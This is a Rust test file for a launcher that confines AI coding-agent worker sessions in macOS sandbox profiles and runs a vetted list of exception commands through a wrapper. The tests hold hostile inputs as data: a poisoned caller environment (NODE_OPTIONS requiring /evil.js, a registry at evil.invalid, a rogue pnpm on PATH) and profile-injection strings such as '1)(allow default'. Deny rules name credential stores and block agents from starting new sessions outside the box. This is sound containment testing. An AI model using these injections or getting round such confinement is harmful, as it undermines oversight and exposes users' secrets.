//! E-WEXCEPT.W1 (DEC-88): the committed list of sandbox exceptions, the launcher's grant by worktree kind,
//! the wrapper that runs one listed command, and the pnpm rule over a warm hoisted install.
compiled!();

use super::*;

const E2E: &str = "[app-e2e]\ncommand = \"pnpm e2e\"\ndir = \"app\"\nworktrees = \"app\"\nbox = \"keel\"\nwhy = \"the app's start needs mach-register and a pty\"\nrisk = \"loopback only, writes the worktree\"\n";
const INSTALL: &str = "[app-install]\ncommand = \"pnpm install --frozen-lockfile\"\ndir = \"app\"\nworktrees = \"app\"\nbox = \"keel-net\"\nwhy = \"a hoisted install\"\nrisk = \"downloads packages\"\n";
const LINT: &str = "[app-lint]\ncommand = \"pnpm lint\"\ndir = \"app\"\nworktrees = \"app\"\nbox = \"none\"\nwhy = \"w\"\nrisk = \"r\"\n";

impl Launcher {
    /// Commit `list` as the main checkout's .keel/worker-exceptions.toml, the HEAD the launcher and the wrapper read.
    fn commit_list(&self, list: &str) {
        std::fs::write(self.main.join(".keel/worker-exceptions.toml"), list).unwrap();
        git(&self.main, &["add", ".keel/worker-exceptions.toml"]);
        git(&self.main, &["commit", "-qm", "exceptions"]);
    }

    fn wrapper(&self) -> String {
        format!("{}/scripts/router-except.sh", self.k.display())
    }

    /// Run the wrapper from `cwd` with `args` as a worker's session would: `token` in KEEL_EXCEPT_TOKEN, and a
    /// hostile caller environment (a PATH whose first `pnpm` is not the router's, NODE_OPTIONS, pnpm config,
    /// TMPDIR) that must not reach the command.
    fn except_as(&self, cwd: &Path, args: &[&str], token: &str) -> (bool, String) {
        let tmp = self.state.join("tmp");
        std::fs::create_dir_all(&tmp).unwrap();
        let o = common::cmd("sh")
            .arg(self.wrapper())
            .args(args)
            .current_dir(cwd)
            .env("PATH", common::path_with(self.state.join("evil")))
            .env("HOME", self.state.join("home"))
            .env("TMPDIR", tmp)
            .env("NODE_OPTIONS", "--require /evil.js")
            .env("pnpm_config_node_linker", "isolated")
            .env("npm_config_registry", "https://evil.invalid")
            .env("KEEL_EXCEPT_TOKEN", token)
            .env("KEEL_EXCEPT_ROOT", &self.main)
            .output()
            .unwrap();
        (o.status.success(), format!("{}{}", String::from_utf8_lossy(&o.stdout), String::from_utf8_lossy(&o.stderr)))
    }

    /// The exception token the launcher gave session `name` (its --settings env).
    fn token(&self, name: &str) -> String {
        let s: serde_json::Value = serde_json::from_str(&option(&bg_argv(&self.state, name), "--settings")).unwrap();
        s["env"]["KEEL_EXCEPT_TOKEN"].as_str().unwrap_or_default().to_string()
    }

    /// A fake `pnpm` on the router-only .router/except-path that records its directory, its arguments and its whole
    /// environment, an `evil/pnpm` first on the caller's PATH that must never run, and a fake sandbox-exec named in
    /// the router-only .router/sandbox-exec that takes the profile inline (-p), records it and runs the rest.
    fn except_shims(&self) {
        let st = self.state.display().to_string();
        let bin = self.state.join("bin");
        let evil = self.state.join("evil");
        std::fs::create_dir_all(&bin).unwrap();
        std::fs::create_dir_all(&evil).unwrap();
        let pnpm = bin.join("pnpm");
        std::fs::write(&pnpm, format!("#!/bin/sh\n{{ echo \"pwd=$(pwd -P) args=$*\"; env | sort; echo .; }} >> '{st}/pnpm-calls'\nexit $(cat '{st}/pnpm-exit' 2>/dev/null || echo 0)\n"))
            .unwrap();
        let bad = evil.join("pnpm");
        std::fs::write(&bad, format!("#!/bin/sh\ntouch '{st}/evil-ran'\n")).unwrap();
        let sbx = bin.join("fake-sandbox-exec");
        std::fs::write(&sbx, format!("#!/bin/sh\n[ \"$1\" = -p ] || exit 99\nprintf '%s' \"$2\" > '{st}/profile'\nshift 2\nexec \"$@\"\n")).unwrap();
        for f in [&pnpm, &bad, &sbx] {
            std::fs::set_permissions(f, std::os::unix::fs::PermissionsExt::from_mode(0o755)).unwrap();
        }
        std::fs::write(self.main.join(".router/sandbox-exec"), format!("{}\n", sbx.display())).unwrap();
        std::fs::write(self.main.join(".router/except-path"), format!("{}:/usr/bin:/bin\n", bin.display())).unwrap();
        let lsof = bin.join("fake-lsof");
        std::fs::write(&lsof, "#!/bin/sh\nprintf 'p1\\nn127.0.0.1:1\\n'\n").unwrap();
        std::fs::set_permissions(&lsof, std::os::unix::fs::PermissionsExt::from_mode(0o755)).unwrap();
        std::fs::write(self.main.join(".router/lsof"), format!("{}\n", lsof.display())).unwrap();
        std::fs::create_dir_all(self.state.join("utmp")).unwrap();
        std::fs::write(self.main.join(".router/except-tmp"), format!("{}\n", self.state.join("utmp").display())).unwrap();
    }
}

fn read_list(l: &Launcher) -> (bool, String) {
    let o = common::cmd("sh").arg(l.wrapper()).arg("list").current_dir(&l.main).output().unwrap();
    (o.status.success(), format!("{}{}", String::from_utf8_lossy(&o.stdout), String::from_utf8_lossy(&o.stderr)))
}

/// Unit: the list reader takes well-formed entries, one tab-separated line each (id, worktrees, box, dir,
/// command), and refuses the whole list on an unknown key, a duplicate id, a missing key, a quote or a
/// backslash in a value, a bad box, kind or dir, a reserved id, or a key outside an entry. It reads the list
/// at the router checkout's HEAD only: an uncommitted edit is not read. No list, no line.
#[test]
fn the_list_reader_takes_valid_entries_and_refuses_the_whole_list_on_a_bad_one() {
    let l = launcher();
    let (ok, out) = read_list(&l);
    assert!(ok && out.is_empty(), "no list: {out}");
    l.commit_list(&format!("# the owner's list\n\n{E2E}\n{INSTALL}"));
    let (ok, out) = read_list(&l);
    assert!(ok, "{out}");
    assert_eq!(out, "app-e2e\tapp\tkeel\tapp\tpnpm e2e\t\napp-install\tapp\tkeel-net\tapp\tpnpm install --frozen-lockfile\t\n");
    std::fs::write(l.main.join(".keel/worker-exceptions.toml"), format!("{E2E}{LINT}")).unwrap();
    assert_eq!(read_list(&l).1.lines().count(), 2, "an uncommitted entry was read");
    git(&l.main, &["checkout", "--", ".keel/worker-exceptions.toml"]);
    for (bad, why) in [
        (E2E.replace("risk =", "extra = \"x\"\nrisk ="), "unknown key"),
        (format!("{E2E}{E2E}"), "duplicate"),
        (E2E.replace("risk = \"loopback only, writes the worktree\"\n", ""), "missing"),
        (E2E.replace("pnpm e2e", "pnpm e2e 'x'"), "line"),
        (E2E.replace("pnpm e2e", "pnpm \\\"e2e"), "line"),
        (E2E.replace("pnpm e2e", "pnpm e2e\\nrm"), "line"),
        (E2E.replace("box = \"keel\"", "box = \"open\""), "box"),
        (E2E.replace("worktrees = \"app\"", "worktrees = \"any\""), "worktrees"),
        (E2E.replace("dir = \"app\"", "dir = \"../x\""), "dir"),
        (E2E.replace("dir = \"app\"", "dir = \"/tmp\""), "dir"),
        (E2E.replace("[app-e2e]", "[list]"), "reserved"),
        (E2E.replace("[app-e2e]", "[profile]"), "reserved"),
        (E2E.replace("[app-e2e]", "[approved]"), "reserved"),
        (E2E.replace("[app-e2e]", "[App]"), "line"),
        (format!("command = \"x\"\n{E2E}"), "outside"),
        (E2E.replace("risk =", "pin = \"../x\"\nrisk ="), "pin"),
    ] {
        l.commit_list(&bad);
        let (ok, out) = read_list(&l);
        assert!(!ok && out.contains("worker-exceptions.toml") && out.contains(why), "{bad:?} not refused for {why}: {out}");
    }
}

/// Unit: the box's profile - deny by default, reads anywhere but the credential stores (~/.ssh, ~/.claude, ~/.claude.json,
/// ~/.config, the keychains, cargo's credentials, ...), writes to the worktree (never its .git link or its .claude,
/// review L6), the temp folder and the worker's pnpm home,
/// loopback only, mach-register and the pty, launchservicesd allowed (owner, W2: AppKit aborts without its check-in) but no
/// com.apple.lsd.*, Apple Events, keychain or pasteboard lookup (review B2); keel-net adds outbound network and nothing else; none has no profile.
#[test]
fn the_box_profile_holds_exactly_the_keel_rules() {
    let l = launcher();
    let profile = |b: &str, ph: &str| {
        let o = common::cmd("sh").arg(l.wrapper()).current_dir(&l.main).args(["profile", b, "/w t", "/tmp/x", ph]).env("HOME", "/h").output().unwrap();
        (o.status.success(), String::from_utf8_lossy(&o.stdout).to_string() + &String::from_utf8_lossy(&o.stderr))
    };
    let keel = concat!(
        "(version 1)\n",
        "(deny default)\n",
        "(import \"system.sb\")\n",
        "(allow process-fork process-exec* process-info* signal sysctl-read)\n",
        "(allow file-read*)\n",
        "(allow file-ioctl pseudo-tty)\n",
        "(allow mach-lookup mach-register)\n",
        "(allow ipc-posix* iokit-open iokit-get-properties user-preference-read)\n",
        "(allow network* (local ip \"localhost:*\"))\n",
        "(allow network* (remote ip \"localhost:*\"))\n",
        "(allow network* (local unix-socket (subpath \"/w t\")) (local unix-socket (subpath \"/tmp/x\")) (remote unix-socket (subpath \"/w t\")) (remote unix-socket (subpath \"/tmp/x\")))\n",
        "(allow file-write* (subpath \"/w t\") (subpath \"/tmp/x\") (subpath \"/ph\") (literal \"/dev/null\") (literal \"/dev/ptmx\") (regex #\"^/dev/ttys[0-9]+$\") (literal \"/dev/tty\"))\n",
        "(deny file-write* (literal \"/w t/.git\") (subpath \"/w t/.claude\"))\n",
        "(deny file-read* (subpath \"/h/.ssh\") (subpath \"/h/.claude\") (literal \"/h/.claude.json\") (subpath \"/h/.config\") (subpath \"/h/.gnupg\") (subpath \"/h/.aws\") (subpath \"/h/.docker\") (subpath \"/h/.kube\") (literal \"/h/.netrc\") (literal \"/h/.git-credentials\") (literal \"/h/.gitconfig\") (literal \"/h/.npmrc\") (literal \"/h/.pypirc\") (literal \"/h/.cargo/credentials\") (literal \"/h/.cargo/credentials.toml\") (subpath \"/h/Library/Keychains\") (subpath \"/h/Library/Cookies\") (subpath \"/h/Library/Application Support\") (subpath \"@KEYS@\"))\n",
        "(deny mach-lookup (global-name-regex #\"^com\\.apple\\.lsd\\.\") (global-name \"com.apple.coreservices.appleevents\") (global-name \"com.apple.SecurityServer\") (global-name \"com.apple.securityd.xpc\") (global-name-regex #\"^com\\.apple\\.(security|secd|trustd)\") (global-name \"com.apple.pasteboard.1\") (global-name \"com.apple.pboard\"))\n",
    );
    // epic review round 1 (important 2): every box denies the approval key dir, as the approved box does
    let keel = keel.replace("@KEYS@", &format!("{}/.router/keys", l.main.display()));
    let keel = keel.as_str();
    assert_eq!(profile("keel", "/ph"), (true, keel.to_string()));
    let deny = keel.lines().find(|x| x.starts_with("(deny mach-lookup")).unwrap();
    assert!(!deny.contains("launchservicesd"), "W2: launchservicesd must be reachable: {deny}");
    for kept in [
        "^com\\.apple\\.lsd\\.",
        "com.apple.coreservices.appleevents",
        "com.apple.SecurityServer",
        "com.apple.securityd.xpc",
        "(security|secd|trustd)",
        "com.apple.pasteboard.1",
        "com.apple.pboard",
    ] {
        assert!(deny.contains(kept), "{kept} no longer denied: {deny}");
    }
    let net = profile("keel-net", "/ph");
    assert!(net.0, "{}", net.1);
    let extra: Vec<&str> = net.1.lines().filter(|x| !keel.lines().any(|k| k == *x)).collect();
    assert_eq!(extra, ["(allow network-outbound (remote ip \"*:*\"))"]);
    // review round 2 (H3): the loopback ports listening at the run's start - the filtering proxies - are denied, last
    let o = common::cmd("sh")
        .arg(l.wrapper())
        .current_dir(&l.main)
        .args(["profile", "keel", "/w t", "/tmp/x", "/ph", "52963", "7000"])
        .env("HOME", "/h")
        .output()
        .unwrap();
    assert!(o.status.success());
    let ported = String::from_utf8_lossy(&o.stdout).to_string();
    assert_eq!(ported, format!("{keel}(deny network-outbound (remote ip \"localhost:52963\") (remote ip \"localhost:7000\"))\n"));
    let o = common::cmd("sh").arg(l.wrapper()).current_dir(&l.main).args(["profile", "keel", "/w t", "/tmp/x", "/ph", "1)(allow default"]).output().unwrap();
    assert!(!o.status.success(), "a port that is not a number reached the profile");
    let nohome = profile("keel", "");
    assert!(nohome.0 && !nohome.1.contains("(subpath \"\")"), "{}", nohome.1);
    assert!(!profile("none", "/ph").0, "box none has no profile");
    let o = common::cmd("sh").arg(l.wrapper()).current_dir(&l.main).args(["profile", "keel", "/w\"t", "/tmp/x", "/ph"]).output().unwrap();
    assert!(!o.status.success(), "a quote in a path reached the profile");
}

/// E-SANDTRIM.W1: the box an approved command runs in (details.box) - keel-net, but the writable set adds the
/// shared git dir and the cargo caches (a merge writes the git dir; not its config or hooks), the read deny adds
/// the approval key, and a last line denies Claude's own binaries, so an approved command cannot start a new
/// session outside the box. The profile is the bound: the router reads every command, this box bounds it.
#[test]
fn the_approved_box_profile_holds_exactly_its_rules() {
    let l = launcher();
    let prof = |b: &str, wt: &str, ph: &str| {
        let o = common::cmd("sh").arg(l.wrapper()).args(["profile", b, wt, "/tmp/x", ph]).current_dir(&l.main).env("HOME", "/h").output().unwrap();
        (o.status.success(), String::from_utf8_lossy(&o.stdout).to_string() + &String::from_utf8_lossy(&o.stderr))
    };
    let (ok, keel) = prof("keel-net", "/w t", "/ph");
    assert!(ok, "{keel}");
    let gd = format!("{}/.git", l.main.display());
    let (ok, approved) = prof("approved", "/w t", "/ph");
    assert!(ok, "{approved}");
    let mut want = String::new();
    let mut seen_writes = false;
    for line in keel.lines() {
        if line.starts_with("(allow file-write* ") {
            seen_writes = true;
            want.push_str(&line.replacen("(literal \"/dev/tty\"))", &format!(
                "(literal \"/dev/tty\") (subpath \"{gd}\") (subpath \"/h/.cargo/registry\") (subpath \"/h/.cargo/git\") (regex #\"^/h/\\.cargo/\\.(package-cache|global-cache)$\"))"), 1));
            want.push('\n');
        } else if line.starts_with("(deny file-write* ") {
            want.push_str(&format!(
                "(deny file-write* (literal \"/w t/.git\") (literal \"{gd}/config\") (subpath \"{gd}/hooks\") (subpath \"{gd}/keel-hooks\") (subpath \"{gd}/info\") (literal \"{gd}/commondir\") (literal \"{gd}/config.worktree\") (regex #\"^{}/worktrees/[^/]+/(commondir|gitdir|config\\.worktree)$\"))\n",
                gd.replace('.', "\\.")
            ));
        } else if line.starts_with("(deny file-read* ") {
            // the read deny is keel's, the approval key dir included (every box denies it)
            assert!(line.ends_with(&format!(" (subpath \"{}/.router/keys\"))", l.main.display())), "{line}");
            want.push_str(line);
            want.push('\n');
        } else if line == "(allow network-outbound (remote ip \"*:*\"))" {
            // keel-net's outbound allow is not the approved box's (details.box: no network beyond localhost)
            continue;
        } else {
            want.push_str(line);
            want.push('\n');
        }
    }
    assert!(seen_writes, "keel-net lost its write allow: {keel}");
    want.push_str("(deny process-exec (literal \"/h/.local/bin/claude\") (subpath \"/h/.local/share/claude\"))\n");
    assert_eq!(approved, want);
    // the worktree's .claude/ is writable here (the merge case): the approve box carries no deny of it
    assert!(!approved.contains("/w t/.claude"), "{approved}");
    // a path with a quote still dies, as for every box
    let o = common::cmd("sh").arg(l.wrapper()).current_dir(&l.main).args(["profile", "approved", "/w\"t", "/tmp/x", "/ph"]).output().unwrap();
    assert!(!o.status.success(), "a quote in a path reached the approved profile");
}

/// E-RUNFIX.W3: approved-net is the approved box plus one outbound allow, after the unix-socket allow and
/// before the file-write rules; the port deny stays last, so every TCP port listening at the run's start is
/// out of reach (Claude Code's filtering proxies among them), and the approved box has no outbound at all.
#[test]
fn the_approved_net_box_adds_outbound_and_keeps_the_port_denies() {
    let l = launcher();
    let prof = |b: &str, ports: &[&str]| {
        let o = common::cmd("sh")
            .arg(l.wrapper())
            .current_dir(&l.main)
            .args(["profile", b, "/w t", "/tmp/x", "/ph"])
            .args(ports)
            .env("HOME", "/h")
            .output()
            .unwrap();
        (o.status.success(), String::from_utf8_lossy(&o.stdout).to_string() + &String::from_utf8_lossy(&o.stderr))
    };
    let outbound = "(allow network-outbound (remote ip \"*:*\"))";
    let (ok, approved) = prof("approved", &[]);
    assert!(ok, "{approved}");
    assert!(!approved.contains(outbound), "the approved box gained outbound network: {approved}");
    let (ok, net) = prof("approved-net", &[]);
    assert!(ok, "{net}");
    let mut want = String::new();
    let mut inserted = false;
    for line in approved.lines() {
        want.push_str(line);
        want.push('\n');
        if line.starts_with("(allow network* (local unix-socket ") {
            want.push_str(outbound);
            want.push('\n');
            inserted = true;
        }
    }
    assert!(inserted, "the approved profile lost its unix-socket allow: {approved}");
    assert_eq!(net, want, "approved-net is not approved plus the one outbound allow");
    let (ok, net_ports) = prof("approved-net", &["52963", "7000"]);
    assert!(ok, "{net_ports}");
    assert_eq!(net_ports, format!("{want}(deny network-outbound (remote ip \"localhost:52963\") (remote ip \"localhost:7000\"))\n"));
    let (ok, approved_ports) = prof("approved", &["52963"]);
    assert!(ok, "{approved_ports}");
    assert!(approved_ports.trim_end().ends_with("(deny network-outbound (remote ip \"localhost:52963\"))"), "{approved_ports}");
    let o = common::cmd("sh").arg(l.wrapper()).current_dir(&l.main).args(["profile", "approved-net", "/w\"t", "/tmp/x", "/ph"]).output().unwrap();
    assert!(!o.status.success(), "a quote in a path reached the approved-net profile");
}

/// The --settings sandbox's excludedCommands and the session's env, from a worker's argv.
fn settings_of(a: &[String]) -> serde_json::Value {
    serde_json::from_str(&option(a, "--settings")).unwrap()
}

fn allowed(a: &[String]) -> Vec<String> {
    let i = a.iter().position(|x| x == "--allowedTools").unwrap();
    a[i + 1..].iter().take_while(|x| !x.starts_with('-')).cloned().collect()
}

fn denied(a: &[String]) -> Vec<String> {
    let i = a.iter().position(|x| x == "--disallowedTools").unwrap();
    a[i + 1..].iter().take_while(|x| !x.starts_with('-')).cloned().collect()
}

/// Integration (E-RUNFIX.W2): a listed exception's call made inside Claude's sandbox refuses at once with
/// the same plain line, before the list or run lookup.
#[test]
fn a_listed_exception_inside_claude_sandbox_refuses_before_any_lookup() {
    let l = launcher();
    let outside = tempfile::tempdir().unwrap();
    let o = common::cmd("sh")
        .arg(l.wrapper())
        .arg("app-e2e")
        .current_dir(outside.path())
        .env("HOME", l.state.join("home"))
        .env("KEEL_EXCEPT_TOKEN", "00000000000000000000000000000000")
        .env("SANDBOX_RUNTIME", "1")
        .output()
        .unwrap();
    let out = format!("{}{}", String::from_utf8_lossy(&o.stdout), String::from_utf8_lossy(&o.stderr));
    assert!(!o.status.success() && out.contains("this call ran inside Claude's sandbox: type the line exactly, alone"), "{out}");
    assert!(!out.contains("no registered worktree") && !out.contains("not on the list"), "the guard did not come first: {out}");
}

/// Integration (UC-ROUTE-5 amended): spawn gives a worker in an app worktree exactly the wrapper call of each
/// entry on the list at the router checkout's HEAD whose kind is app - in excludedCommands, as an exact
/// allowedTools entry and named in the env and the run dir; a worktree of another kind, a --review worker and
/// an entry only in the working tree or on a branch get none. resume re-reads the list.
#[test]
fn spawn_and_resume_grant_each_listed_exception_of_the_worktrees_kind_and_nothing_else() {
    let l = launcher();
    std::fs::create_dir_all(l.wt.join("app")).unwrap();
    l.commit_list(&format!("{E2E}{INSTALL}"));
    git(&l.main, &["branch", "more"]);
    std::fs::write(l.main.join(".keel/worker-exceptions.toml"), format!("{E2E}{INSTALL}{LINT}")).unwrap();
    let w = l.wrapper();
    let calls_of = |ids: &[&str]| ids.iter().map(|i| format!("{w} {i}")).collect::<Vec<_>>();
    // E-SANDTRIM.W1: every non-review run holds the one approval wrapper call, first in excludedCommands
    let approved = calls_of(&["approved"])[0].clone();

    let (ok, out) = l.run(&["spawn", "a", l.wt.to_str().unwrap(), ".router/briefs/b.md", "opus"]);
    assert!(ok, "{out}");
    let a = bg_argv(&l.state, "a");
    let s = settings_of(&a);
    assert_eq!(s["sandbox"]["excludedCommands"], serde_json::json!([approved, format!("{w} app-e2e"), format!("{w} app-install")]), "{s}");
    assert_eq!(s["sandbox"]["allowUnsandboxedCommands"], false);
    let allow = allowed(&a);
    let mut want = bash_pairs(WORKER_GRANTS);
    want.extend(calls_of(&["app-e2e", "app-install"]).iter().map(|c| format!("Bash({c})")));
    want.push(format!("Bash({approved})"));
    assert_eq!(allow, want, "the allow list");
    assert_eq!(s["env"]["KEEL_EXCEPTIONS"], "app-e2e app-install");
    assert_eq!(s["env"]["KEEL_EXCEPT"], w.as_str());
    assert_eq!(s["env"]["KEEL_APPROVED"], approved);
    assert_eq!(std::fs::read_to_string(run_dir(&l, "a").join("exceptions")).unwrap(), "app-e2e app-install\n");
    let start = a.last().unwrap();
    assert!(
        start.contains(&format!("{w} app-e2e")) && start.contains(&format!("{w} app-install")),
        "the start prompt does not print the granted exceptions as literal lines"
    );
    assert!(!start.contains("$KEEL_EXCEPTIONS"), "the start prompt names $KEEL_EXCEPTIONS");

    // another kind: the approval only
    let (ok, out) = l.run(&["spawn", "b", l.wt2.to_str().unwrap(), ".router/briefs/b.md", "opus"]);
    assert!(ok, "{out}");
    let b = worker_argv(&l.state, "b");
    assert_eq!(settings_of(&b)["sandbox"]["excludedCommands"], serde_json::json!([approved]), "{b:?}");
    assert_eq!(settings_of(&b)["env"]["KEEL_EXCEPTIONS"], "");
    assert_eq!(settings_of(&b)["env"]["KEEL_APPROVED"], approved);
    assert!(allowed(&b).contains(&format!("Bash({approved})")), "a worker of another kind got no approval call");
    assert_eq!(std::fs::read_to_string(run_dir(&l, "b").join("exceptions")).unwrap(), "\n");
    l.stop("a");
    let (ok, out) = l.run(&["spawn", "r", l.wt.to_str().unwrap(), ".router/briefs/b.md", "opus", "--review"]);
    assert!(ok, "{out}");
    let r = argv_of(&l.state, "r", true);
    assert!(settings_of(&r)["sandbox"].get("excludedCommands").is_none(), "a reviewer got an exception");
    assert!(settings_of(&r)["env"].get("KEEL_APPROVED").is_none(), "a reviewer got an approval");
    l.stop("r");

    // resume re-reads the list: an entry committed since the spawn reaches the worker
    git(&l.main, &["add", ".keel/worker-exceptions.toml"]);
    git(&l.main, &["commit", "-qm", "lint"]);
    let sid = std::fs::read_to_string(run_dir(&l, "a").join("session")).unwrap();
    write_transcript(&l, &l.wt, sid.trim(), &[user_line("2027-01-15T07:00:00Z")]);
    let (ok, out) = l.run(&["resume", "a"]);
    assert!(ok, "{out}");
    let s = settings_of(&bg_argv(&l.state, "a"));
    assert_eq!(
        s["sandbox"]["excludedCommands"],
        serde_json::json!([approved, format!("{w} app-e2e"), format!("{w} app-install"), format!("{w} app-lint")]),
        "{s}"
    );
    assert!(bg_argv(&l.state, "a").last().unwrap().contains(&format!("{w} app-lint")), "the resume prompt does not print the new exception as a literal line");
    assert!(!bg_argv(&l.state, "a").last().unwrap().contains("$KEEL_EXCEPTIONS"), "the resume prompt names $KEEL_EXCEPTIONS");
}

/// Integration: every worker's env turns pnpm's pre-run install off; over a real hoisted app/node_modules the
/// install verbs are denied and pnpm install / add leave the grant; without one, today's grant stands.
#[test]
fn every_worker_skips_pnpms_pre_run_install_and_a_hoisted_install_denies_the_install_verbs() {
    let l = launcher();
    let (ok, out) = l.run(&["spawn", "p", l.wt2.to_str().unwrap(), ".router/briefs/b.md", "opus"]);
    assert!(ok, "{out}");
    assert_eq!(settings_of(&worker_argv(&l.state, "p"))["env"]["pnpm_config_verify_deps_before_run"], "false");
    std::fs::create_dir_all(l.wt.join("app")).unwrap();
    let (ok, out) = l.run(&["spawn", "q", l.wt.to_str().unwrap(), ".router/briefs/b.md", "opus"]);
    assert!(ok, "{out}");
    let q = worker_argv(&l.state, "q");
    assert_eq!(settings_of(&q)["env"]["pnpm_config_verify_deps_before_run"], "false");
    l.stop("q");
    let nm = l.wt.join("app/node_modules");
    std::fs::create_dir_all(&nm).unwrap();
    std::fs::write(nm.join(".modules.yaml"), "{\n  \"layoutVersion\": 5,\n  \"nodeLinker\": \"hoisted\",\n  \"x\": 1\n}\n").unwrap();
    let (ok, out) = l.run(&["spawn", "h", l.wt.to_str().unwrap(), ".router/briefs/b.md", "opus"]);
    assert!(ok, "{out}");
    let h = bg_argv(&l.state, "h");
    let allow = allowed(&h);
    let verbs = ["install", "i", "add", "remove", "rm", "update", "up"];
    for v in ["install", "add"] {
        assert!(!allow.iter().any(|x| x.starts_with(&format!("Bash(pnpm {v}"))), "pnpm {v} still granted over a hoisted install: {allow:?}");
    }
    assert!(allow.contains(&"Bash(pnpm run *)".to_string()));
    let deny = denied(&h);
    for v in verbs {
        for p in bash_pairs([format!("pnpm {v}").as_str()]) {
            assert!(deny.contains(&p), "{p} not denied over a hoisted install: {deny:?}");
        }
    }
    assert!(nm.join(".modules.yaml").exists(), "the launcher touched the warm install");
    assert!(h.last().unwrap().contains("an install is a request like any other"), "the prompt does not send an install to the owner");
    assert!(!h.last().unwrap().contains("app-install"), "the prompt names the dropped app-install exception");
}

/// Integration: the wrapper runs a granted entry from its worker's own app worktree - in the entry's dir, in a fixed
/// environment (none of the caller's PATH, NODE_OPTIONS, npm/pnpm config or TMPDIR; review M4), pnpm's pre-run
/// install off, inside the box's profile passed inline (review H3) - and logs one line; it refuses the router or main
/// checkout, a dir in no registered worktree, a worktree with no worker run, an id the run was not granted, extra
/// arguments, a missing app install and a worktree whose .git no longer links.
#[test]
fn the_wrapper_runs_only_a_granted_entry_from_its_workers_own_worktree_and_logs_it() {
    let l = launcher();
    l.except_shims();
    std::fs::create_dir_all(l.wt.join("app/node_modules")).unwrap();
    l.commit_list(&format!("{E2E}{INSTALL}"));
    let (ok, out) = l.run(&["spawn", "a", l.wt.to_str().unwrap(), ".router/briefs/b.md", "opus"]);
    assert!(ok, "{out}");
    let rd = run_dir(&l, "a");
    let tok = l.token("a");
    assert_eq!(tok.len(), 32, "no token in the session's env");

    let (ok, out) = l.except_as(&l.wt.join("app"), &["app-e2e"], &tok);
    assert!(ok, "{out}");
    let rec = std::fs::read_to_string(l.state.join("pnpm-calls")).unwrap();
    let app = l.wt.join("app");
    assert!(rec.contains(&format!("pwd={} args=e2e", app.display())), "{rec}");
    assert!(rec.contains("pnpm_config_verify_deps_before_run=false") && rec.contains("KEEL_BOXED=1"), "{rec}");
    for leak in ["pnpm_config_node_linker", "NODE_OPTIONS", "npm_config_registry", "KEEL_EXCEPT_TOKEN", "/evil"] {
        assert!(!rec.contains(leak), "the caller's {leak} reached the command: {rec}");
    }
    assert!(!l.state.join("evil-ran").exists(), "the caller's PATH chose pnpm");
    // review round 2 (B1): TMPDIR is a private, owner-only dir made for the run under the user temp folder (here the
    // seam's), the only temp the box writes; it is removed after a run that exits 0
    let utmp = std::fs::canonicalize(l.state.join("utmp")).unwrap();
    let t = rec.lines().find_map(|x| x.strip_prefix("TMPDIR=")).unwrap_or_else(|| panic!("no TMPDIR: {rec}")).trim_end_matches('/').to_string();
    assert!(t.starts_with(&format!("{}/keel-ex.", utmp.display())), "TMPDIR is not a private dir of the run: {t}");
    assert!(!Path::new(&t).exists(), "the private temp dir outlived a run that exited 0");
    // W2: Chromium makes its single-instance socket dir under MAC_CHROMIUM_TMPDIR (else the per-user temp dir, which
    // the box denies), so it is the run's own temp dir
    assert!(rec.lines().any(|x| x == format!("MAC_CHROMIUM_TMPDIR={t}")), "no MAC_CHROMIUM_TMPDIR at the run's temp dir: {rec}");
    let prof = std::fs::read_to_string(l.state.join("profile")).unwrap();
    assert!(prof.contains("(deny default)") && prof.contains(&format!("(subpath \"{}\")", l.wt.display())), "{prof}");
    assert!(
        prof.contains(&format!("(subpath \"{t}\")")) && !prof.contains(&format!("(subpath \"{}\")", utmp.display())),
        "the box writes more than the run's temp dir: {prof}"
    );
    assert!(!prof.contains("(remote unix-socket)"), "unix sockets anywhere: {prof}");
    let log = std::fs::read_to_string(rd.join("exceptions.log")).unwrap();
    assert_eq!(log.lines().count(), 1, "{log}");
    assert!(log.contains("worker=a id=app-e2e exit=0"), "{log}");

    // the command's exit is the wrapper's, and logged
    std::fs::write(l.state.join("pnpm-exit"), "3").unwrap();
    let o = common::cmd("sh")
        .arg(l.wrapper())
        .arg("app-e2e")
        .current_dir(&l.wt)
        .env("KEEL_EXCEPT_TOKEN", &tok)
        .env("KEEL_EXCEPT_ROOT", &l.main)
        .env("HOME", l.state.join("home"))
        .output()
        .unwrap();
    assert_eq!(o.status.code(), Some(3), "{}", String::from_utf8_lossy(&o.stderr));
    assert!(std::fs::read_to_string(rd.join("exceptions.log")).unwrap().contains("worker=a id=app-e2e exit=3"));
    let kept = String::from_utf8_lossy(&o.stderr).split("temp dir is kept: ").nth(1).map(|x| x.trim().to_string()).unwrap_or_default();
    let meta = std::fs::metadata(&kept).unwrap_or_else(|e| panic!("a failed run's temp dir is not kept ({kept}): {e}"));
    assert_eq!(std::os::unix::fs::PermissionsExt::mode(&meta.permissions()) & 0o777, 0o700, "the run's temp dir is not owner-only");
    std::fs::remove_file(l.state.join("pnpm-exit")).unwrap();

    let outside = tempfile::tempdir().unwrap();
    for (cwd, args, why) in [
        (l.main.clone(), vec!["app-e2e"], "router or main checkout"),
        (outside.path().to_path_buf(), vec!["app-e2e"], "is in no registered worktree"),
        (l.wt2.clone(), vec!["app-e2e"], "no worker run"),
        (l.wt.clone(), vec!["app-lint"], "not granted"),
        (l.wt.clone(), vec!["app-e2e", "x"], "usage"),
        (l.wt.clone(), vec![], "usage"),
    ] {
        let (ok, out) = l.except_as(&cwd, &args, &tok);
        assert!(!ok && out.contains(why), "{cwd:?} {args:?} not refused for {why}: {out}");
    }
    std::fs::remove_dir_all(l.wt.join("app/node_modules")).unwrap();
    let (ok, out) = l.except_as(&l.wt, &["app-e2e"], &tok);
    assert!(!ok && out.contains("no app install"), "{out}");
    // review round 1 (I4): no entry is exempt from the install check - an install is the owner's
    let (ok, out) = l.except_as(&l.wt, &["app-install"], &tok);
    assert!(!ok && out.contains("no app install"), "an install entry ran without an install: {out}");
    std::fs::create_dir_all(l.wt.join("app/node_modules")).unwrap();
    let (ok, out) = l.except_as(&l.wt, &["app-install"], &tok);
    assert!(ok, "{out}");
    assert!(std::fs::read_to_string(l.state.join("profile")).unwrap().contains("(allow network-outbound (remote ip \"*:*\"))"));
    let link = std::fs::read_to_string(l.wt.join(".git")).unwrap();
    std::fs::write(l.wt.join(".git"), "gitdir: /elsewhere\n").unwrap();
    let (ok, out) = l.except_as(&l.wt, &["app-install"], &tok);
    assert!(!ok && out.contains("does not link to this repository as git made it"), "{out}");
    std::fs::write(l.wt.join(".git"), link).unwrap();
    assert_eq!(std::fs::read_to_string(rd.join("exceptions.log")).unwrap().lines().count(), 3, "refusals are not runs");
}

